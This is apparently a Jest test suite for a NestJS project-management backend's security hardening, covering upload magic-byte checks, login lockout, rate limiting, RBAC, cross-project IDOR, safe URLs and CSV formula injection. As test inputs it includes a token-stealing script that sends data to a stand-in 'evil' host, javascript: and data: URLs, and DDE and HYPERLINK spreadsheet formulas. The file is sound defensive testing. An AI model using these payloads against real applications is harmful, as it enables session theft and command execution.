import { BadRequestException, ForbiddenException, HttpException, NotFoundException } from '@nestjs/common';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { PermissionService } from '../permissions/permission.service';
import { ProjectsService } from '../../projects/projects.module';
import { TasksService } from '../../tasks/tasks.module';
import {
  endOfDayCN,
  normalizeSafeHttpUrl,
  sanitizeCsvCell,
  startOfDayCN,
  todayDateStrCN,
  toDateOnly,
} from '../utils/date.util';
import { getCanonicalSafeMime, verifyImageMagicBytes } from './file-validation.util';
import { RateLimitService } from './rate-limit.service';

describe('Public-Internet Security Hardening & IDOR Protection', () => {
  describe('File Upload XSS & Magic-Byte Verification', () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'dd-sec-test-'));

    afterAll(() => {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    });

    it('rejects disguised HTML/XSS script saved with .png extension', () => {
      const xssFile = path.join(tmpDir, 'xss.png');
      fs.writeFileSync(xssFile, '<script>fetch("https://evil/?t="+localStorage.dd_gantt_token)</script>');
      expect(verifyImageMagicBytes(xssFile, '.png')).toBe(false);
    });

    it('accepts genuine PNG and JPEG magic bytes', () => {
      const pngFile = path.join(tmpDir, 'real.png');
      fs.writeFileSync(pngFile, Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0]));
      expect(verifyImageMagicBytes(pngFile, '.png')).toBe(true);

      const jpgFile = path.join(tmpDir, 'real.jpg');
      fs.writeFileSync(jpgFile, Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10]));
      expect(verifyImageMagicBytes(jpgFile, '.jpg')).toBe(true);
    });

    it('derives safe canonical MIME types ignoring attacker-supplied types', () => {
      expect(getCanonicalSafeMime('.png')).toBe('image/png');
      expect(getCanonicalSafeMime('.pdf')).toBe('application/octet-stream');
      expect(getCanonicalSafeMime('.html')).toBe('application/octet-stream');
      expect(getCanonicalSafeMime('.svg')).toBe('application/octet-stream');
    });
  });

  describe('Rate Limiting & Brute-Force Login Lockout', () => {
    it('locks account after 5 consecutive login failures and clears on success', () => {
      const svc = new RateLimitService();
      try {
        for (let i = 0; i < 5; i++) {
          expect(() => svc.assertLoginNotLocked('admin', '1.2.3.4')).not.toThrow();
          svc.recordLoginFailure('admin', '1.2.3.4');
        }
        expect(() => svc.assertLoginNotLocked('admin', '1.2.3.4')).toThrow(HttpException);

        svc.clearLoginFailure('admin');
        expect(() => svc.assertLoginNotLocked('admin', '5.6.7.8')).not.toThrow();
      } finally {
        svc.onModuleDestroy();
      }
    });

    it('throttles burst requests beyond window limit', () => {
      const svc = new RateLimitService();
      try {
        expect(svc.consume('k', 2, 60_000).allowed).toBe(true);
        expect(svc.consume('k', 2, 60_000).allowed).toBe(true);
        expect(svc.consume('k', 2, 60_000).allowed).toBe(false);
      } finally {
        svc.onModuleDestroy();
      }
    });
  });

  describe('RBAC Field-Level & Bug Reopen Hardening', () => {
    const perms = new PermissionService();

    it('blocks pure assignee from modifying task description', () => {
      expect(() =>
        perms.assertTaskUpdateAllowed(
          { isSystemAdmin: false, roles: ['MEMBER'], projectStatus: 'ACTIVE' },
          { kind: 'TASK', domain: 'FRONTEND', assigneeId: 'u1', creatorId: 'pm', status: 'IN_PROGRESS' },
          ['description'],
          undefined,
          'u1',
        ),
      ).toThrow(ForbiddenException);
    });

    it('blocks pure MEMBER assignee from reopening a DONE or PENDING_VERIFY Bug', () => {
      expect(() =>
        perms.assertTaskUpdateAllowed(
          { isSystemAdmin: false, roles: ['MEMBER'], projectStatus: 'ACTIVE' },
          { kind: 'BUG', domain: 'BACKEND', assigneeId: 'dev1', creatorId: 'qa1', status: 'DONE' },
          ['status'],
          'IN_PROGRESS',
          'dev1',
        ),
      ).toThrow(ForbiddenException);

      expect(() =>
        perms.assertTaskUpdateAllowed(
          { isSystemAdmin: false, roles: ['MEMBER'], projectStatus: 'ACTIVE' },
          { kind: 'BUG', domain: 'BACKEND', assigneeId: 'dev1', creatorId: 'qa1', status: 'PENDING_VERIFY' },
          ['status'],
          'IN_PROGRESS',
          'dev1',
        ),
      ).toThrow(ForbiddenException);
    });

    it('blocks Bug reporter without domain ownership from tampering with estimatedHours or schedule', () => {
      expect(() =>
        perms.assertTaskUpdateAllowed(
          { isSystemAdmin: false, roles: ['MEMBER'], projectStatus: 'ACTIVE' },
          { kind: 'BUG', domain: 'BACKEND', assigneeId: 'dev1', creatorId: 'reporter1', status: 'TODO' },
          ['estimatedHours'],
          undefined,
          'reporter1',
        ),
      ).toThrow(ForbiddenException);
    });
  });

  describe('Cross-Project IDOR, Archive Lock & Inbox Privacy', () => {
    const perms = new PermissionService();

    it('rejects cross-project milestone delete and iteration update with 404', async () => {
      const mockPrisma: any = {
        project: {
          findUnique: jest.fn(async () => ({
            id: 'proj-A',
            status: 'ACTIVE',
            members: [{ userId: 'u-pm', roles: ['PM'] }],
          })),
        },
        projectMilestone: {
          findFirst: jest.fn(async () => null), // belongs to proj-B, not proj-A
          delete: jest.fn(),
        },
        projectIteration: {
          findFirst: jest.fn(async () => null),
          update: jest.fn(),
        },
      };
      const svc = new ProjectsService(mockPrisma, perms);
      const pmUser = { id: 'u-pm', isSystemAdmin: false } as any;

      await expect(svc.deleteMilestone('proj-A', 'ms-in-proj-B', pmUser)).rejects.toThrow(NotFoundException);
      expect(mockPrisma.projectMilestone.delete).not.toHaveBeenCalled();

      await expect(
        svc.updateIteration('proj-A', 'iter-in-proj-B', pmUser, { name: 'Hacked' }),
      ).rejects.toThrow(NotFoundException);
      expect(mockPrisma.projectIteration.update).not.toHaveBeenCalled();
    });

    it('blocks editing ARCHIVED project metadata without explicit unarchive', async () => {
      const mockPrisma: any = {
        project: {
          findUnique: jest.fn(async () => ({
            id: 'p-arch',
            status: 'ARCHIVED',
            startDate: new Date('2025-01-01T00:00:00Z'),
            endDate: new Date('2025-12-31T00:00:00Z'),
            members: [{ userId: 'u-pm', roles: ['PM'] }],
          })),
          update: jest.fn(),
        },
      };
      const svc = new ProjectsService(mockPrisma, perms);
      await expect(
        svc.updateProject('p-arch', { id: 'u-pm', isSystemAdmin: false } as any, { name: 'Tampered' }),
      ).rejects.toThrow(ForbiddenException);
    });

    it('blocks cross-project task move and other users reading private inbox audit logs', async () => {
      const mockPrisma: any = {
        task: {
          findFirst: jest.fn(async ({ where }) => {
            if (where.id === 'task-in-A') {
              return { id: 'task-in-A', projectId: 'proj-A', kind: 'TASK', domain: 'BACKEND', creatorId: 'u1', deletedAt: null };
            }
            if (where.id === 'inbox-victim') {
              return { id: 'inbox-victim', projectId: null, creatorId: 'victim-user', deletedAt: null };
            }
            return null;
          }),
        },
        taskAuditLog: { findMany: jest.fn() },
      };
      const tasksSvc = new TasksService(mockPrisma, {} as any, perms);

      await expect(
        tasksSvc.updateTask('task-in-A', { id: 'u1', isSystemAdmin: false } as any, { projectId: 'proj-B' }),
      ).rejects.toThrow(BadRequestException);

      await expect(
        tasksSvc.listAuditLogs('inbox-victim', { id: 'attacker', isSystemAdmin: true } as any),
      ).rejects.toThrow(ForbiddenException);
      expect(mockPrisma.taskAuditLog.findMany).not.toHaveBeenCalled();
    });
  });

  describe('Date Validation, CST Timezone, Safe URLs & CSV Injection Neutralization', () => {
    it('rejects invalid calendar dates', () => {
      expect(() => toDateOnly('2026-02-31')).toThrow(BadRequestException);
      expect(() => toDateOnly('not-a-date')).toThrow(BadRequestException);
      expect(toDateOnly('2026-02-28')?.toISOString()).toBe('2026-02-28T00:00:00.000Z');
    });

    it('computes Asia/Shanghai (+08:00) boundaries accurately across midnight', () => {
      // 2026-12-13T16:30:00Z is 2026-12-14 00:30:00 CST (+08:00)
      expect(todayDateStrCN(new Date('2026-12-13T16:30:00.000Z'))).toBe('2026-12-14');
      expect(startOfDayCN('2026-12-14').toISOString()).toBe('2026-12-13T16:00:00.000Z');
      expect(endOfDayCN('2026-12-14').toISOString()).toBe('2026-12-14T15:59:59.999Z');
    });

    it('blocks javascript: and data: URLs while allowing https://', () => {
      expect(() => normalizeSafeHttpUrl('javascript:alert(1)')).toThrow(BadRequestException);
      expect(() => normalizeSafeHttpUrl('data:text/html,<script>1</script>')).toThrow(BadRequestException);
      expect(normalizeSafeHttpUrl('https://docs.example.com/prd')).toBe('https://docs.example.com/prd');
    });

    it('neutralizes Excel CSV formula injection prefixes', () => {
      expect(sanitizeCsvCell('=CMD|\' /C calc\'!A0')).toBe(`"'=CMD|' /C calc'!A0"`);
      expect(sanitizeCsvCell('+SUM(A1:A2)')).toBe(`"'+SUM(A1:A2)"`);
      expect(sanitizeCsvCell('@HYPERLINK("http://evil")')).toBe(`"'@HYPERLINK(""http://evil"")"`);
      expect(sanitizeCsvCell('正常任务标题')).toBe(`"正常任务标题"`);
    });
  });
});
